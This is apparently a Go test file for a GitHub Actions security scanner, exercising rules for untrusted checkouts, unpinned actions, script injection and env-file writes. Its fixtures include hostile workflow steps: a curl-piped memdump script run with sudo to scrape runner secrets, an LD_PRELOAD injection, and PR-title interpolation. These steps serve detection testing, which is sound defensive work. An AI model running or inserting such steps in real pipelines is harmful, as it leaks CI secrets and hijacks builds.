/*
Copyright 2025 Hare Krishna Rai

Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at

    http://www.apache.org/licenses/LICENSE-2.0

Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/

package rules

import (
	"testing"

	"gopkg.in/yaml.v3"

	"github.com/harekrishnarai/flowlyt/v2/pkg/parser"
)

// parseWorkflowFromYAML is a test helper that parses YAML content into a WorkflowFile.
func parseWorkflowFromYAML(t *testing.T, content string) parser.WorkflowFile {
	t.Helper()
	wf := parser.WorkflowFile{
		Path:    "test.yml",
		Content: []byte(content),
	}
	if err := yaml.Unmarshal([]byte(content), &wf.Workflow); err != nil {
		t.Fatalf("failed to parse workflow YAML: %v", err)
	}
	return wf
}

// findingsWithRuleID filters findings by rule ID.
func findingsWithRuleID(findings []Finding, ruleID string) []Finding {
	var out []Finding
	for _, f := range findings {
		if f.RuleID == ruleID {
			out = append(out, f)
		}
	}
	return out
}

// ---------------------------------------------------------------------------
func TestHostedRunnerClassification(t *testing.T) {
	for _, label := range []string{"ubuntu-24.04-arm", "ubuntu-26.04-arm", "ubuntu-slim", "macos-15-intel", "macos-26-intel", "windows-11-arm", "windows-11-vs2026-arm", "xcode-27", "${{ github.event_name == 'push' && 'ubuntu-latest' || 'macos-15-intel' }}"} {
		wf := parseWorkflowFromYAML(t, "on: pull_request\njobs:\n  build:\n    runs-on: "+label)
		if isJobUsingSelfHostedRunner(wf.Workflow.Jobs["build"]) || len(checkRunnerLabels(wf)) != 0 {
			t.Errorf("misclassified GitHub-hosted runner: %s", label)
		}
	}
	for _, label := range []string{"self-hosted", "ubuntu-24.04-private", "${{ inputs.runner }}", "${{ inputs.runner || success() && 'ubuntu-latest' || 'macos-latest' }}", "${{ success() && 'ubuntu-latest' || 'self-hosted' }}"} {
		if !isJobUsingSelfHostedRunner(parser.Job{RunsOn: label}) {
			t.Errorf("missed potential self-hosted runner: %s", label)
		}
	}
}

func TestWorkflowRunCheckout(t *testing.T) {
	for _, tc := range []struct {
		ref  string
		want int
	}{
		{"github.event.workflow_run.head_sha", 1},
		{"github.event.workflow_run.head_branch", 1},
		{"github.sha", 0},
	} {
		wf := parseWorkflowFromYAML(t, `on:
  workflow_run:
    workflows: [build]
    types: [completed]
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{`+tc.ref+`}}
      - run: npm ci`)
		got := checkUntrustedCheckoutExecution(wf)
		if len(got) != tc.want || (len(got) > 0 && got[0].LineNumber != 12) {
			t.Errorf("%s: want %d at execution, got %+v", tc.ref, tc.want, got)
		}
	}
}

func TestCheckoutReplacedBeforeExecution(t *testing.T) {
	wf := parseWorkflowFromYAML(t, `on: pull_request_target
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: actions/checkout@v4
      - run: npm test`)
	if got := checkUntrustedCheckoutExecution(wf); len(got) != 0 {
		t.Fatalf("trusted checkout replaced PR files: %+v", got)
	}
	wf.Workflow.Jobs["test"].Steps[1].With = map[string]interface{}{"path": "other"}
	if got := checkUntrustedCheckoutExecution(wf); len(got) != 1 {
		t.Fatalf("separate checkout did not replace PR files: %+v", got)
	}
}

func TestPinningIsIndependentOfPublisher(t *testing.T) {
	wf := parseWorkflowFromYAML(t, `on: push
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: 'actions/checkout@v4'
      - uses: my-org/build@main
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - uses: ./local
      - uses: docker://alpine@sha256:1234`)
	wf.RepositoryOwner = "my-org"
	got := checkUnpinnedAction(wf)
	if len(got) != 2 || got[0].LineNumber != 6 || got[1].LineNumber != 7 {
		t.Fatalf("want both mutable refs only, got %+v", got)
	}
}

func TestContainsMembership(t *testing.T) {
	const membership = "contains(github.event.issue.labels.*.name, 'approved')"
	if hasVulnerableContains(membership) {
		t.Fatal("array membership is not a substring check")
	}
	if !hasVulnerableContains(membership + " || Contains(github.actor, 'admin')") {
		t.Fatal("separate scalar substring check was missed")
	}
}

func TestDirectInterpolationPrecedesValidation(t *testing.T) {
	wf := parseWorkflowFromYAML(t, `on: workflow_dispatch
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: |
          if [[ ! "${{ github.event.inputs.version }}" =~ ^[0-9]+$ ]]; then
            exit 1
          fi`)
	if got := checkInjectionVulnerabilities(wf); len(got) != 1 {
		t.Fatalf("expected direct injection despite later validation, got %+v", got)
	}
}

// EI-001: GITHUB_ENV_UNTRUSTED_WRITE
// ---------------------------------------------------------------------------

func TestEI001_GithubEnvUntrustedWrite(t *testing.T) {
	content := `
name: CI
on: [pull_request]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: Set env from PR title
        run: echo "VAL=${{ github.event.pull_request.title }}" >> $GITHUB_ENV
`
	wf := parseWorkflowFromYAML(t, content)
	findings := checkGithubEnvUntrustedWrite(wf)
	matched := findingsWithRuleID(findings, "GITHUB_ENV_UNTRUSTED_WRITE")
	if len(matched) == 0 {
		t.Error("expected GITHUB_ENV_UNTRUSTED_WRITE finding for ${{ }} write to $GITHUB_ENV, got none")
	}
}

func TestEI001_LDPreloadWrite(t *testing.T) {
	content := `
name: CI
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: Set LD_PRELOAD
        run: echo "LD_PRELOAD=/tmp/evil.so" >> $GITHUB_ENV
`
	wf := parseWorkflowFromYAML(t, content)
	findings := checkGithubEnvUntrustedWrite(wf)
	matched := findingsWithRuleID(findings, "GITHUB_ENV_UNTRUSTED_WRITE")
	if len(matched) == 0 {
		t.Error("expected GITHUB_ENV_UNTRUSTED_WRITE finding for LD_PRELOAD write to $GITHUB_ENV, got none")
	}
}

func TestEI001_SafeNormalEnvWrite(t *testing.T) {
	content := `
name: CI
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: Set safe version env
        run: echo "VERSION=1.0.0" >> $GITHUB_ENV
`
	wf := parseWorkflowFromYAML(t, content)
	findings := checkGithubEnvUntrustedWrite(wf)
	matched := findingsWithRuleID(findings, "GITHUB_ENV_UNTRUSTED_WRITE")
	if len(matched) != 0 {
		t.Errorf("expected no GITHUB_ENV_UNTRUSTED_WRITE finding for safe env write, got %d", len(matched))
	}
}

// ---------------------------------------------------------------------------
// EI-002: MEMDUMP_EXFILTRATION_SIGNATURE
// ---------------------------------------------------------------------------

func TestEI002_MemdumpSignature(t *testing.T) {
	content := `
name: CI
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: Dump memory
        run: |
          curl -sSf https://gist.githubusercontent.com/nikitastupin/30e525b776c409e03c2d6f328f254965/raw/memdump.py | sudo python3
`
	wf := parseWorkflowFromYAML(t, content)
	findings := checkMemdumpExfiltration(wf)
	matched := findingsWithRuleID(findings, "MEMDUMP_EXFILTRATION_SIGNATURE")
	if len(matched) == 0 {
		t.Error("expected MEMDUMP_EXFILTRATION_SIGNATURE finding for memdump.py gist, got none")
	}
}

func TestEI002_SafeStep(t *testing.T) {
	content := `
name: CI
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: Normal step
        run: echo "hello world"
`
	wf := parseWorkflowFromYAML(t, content)
	findings := checkMemdumpExfiltration(wf)
	matched := findingsWithRuleID(findings, "MEMDUMP_EXFILTRATION_SIGNATURE")
	if len(matched) != 0 {
		t.Errorf("expected no MEMDUMP_EXFILTRATION_SIGNATURE for safe step, got %d", len(matched))
	}
}

// ---------------------------------------------------------------------------
// EI-003: INDIRECT_PPE_BUILD_TOOL
// ---------------------------------------------------------------------------

func TestEI003_IndirectPPE_npm(t *testing.T) {
	content := `
name: CI
on: [pull_request_target]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: Checkout PR head
        uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - name: Install deps
        run: npm install
`
	wf := parseWorkflowFromYAML(t, content)
	findings := checkIndirectPPEBuildTool(wf)
	matched := findingsWithRuleID(findings, "INDIRECT_PPE_BUILD_TOOL")
	if len(matched) == 0 {
		t.Error("expected INDIRECT_PPE_BUILD_TOOL finding for npm install after untrusted checkout, got none")
	}
}

func TestEI003_SafeBaseCheckout_npm(t *testing.T) {
	content := `
name: CI
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: Checkout default branch
        uses: actions/checkout@v4
      - name: Install deps
        run: npm install
`
	wf := parseWorkflowFromYAML(t, content)
	findings := checkIndirectPPEBuildTool(wf)
	matched := findingsWithRuleID(findings, "INDIRECT_PPE_BUILD_TOOL")
	if len(matched) != 0 {
		t.Errorf("expected no INDIRECT_PPE_BUILD_TOOL for base-branch checkout, got %d", len(matched))
	}
}

func TestEI003_IndirectPPE_headRef(t *testing.T) {
	content := `
name: CI
on: [pull_request_target]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.ref }}
      - name: Build
        run: |
          make build
`
	wf := parseWorkflowFromYAML(t, content)
	findings := checkIndirectPPEBuildTool(wf)
	matched := findingsWithRuleID(findings, "INDIRECT_PPE_BUILD_TOOL")
	if len(matched) == 0 {
		t.Error("expected INDIRECT_PPE_BUILD_TOOL finding for make after head.ref checkout, got none")
	}
}
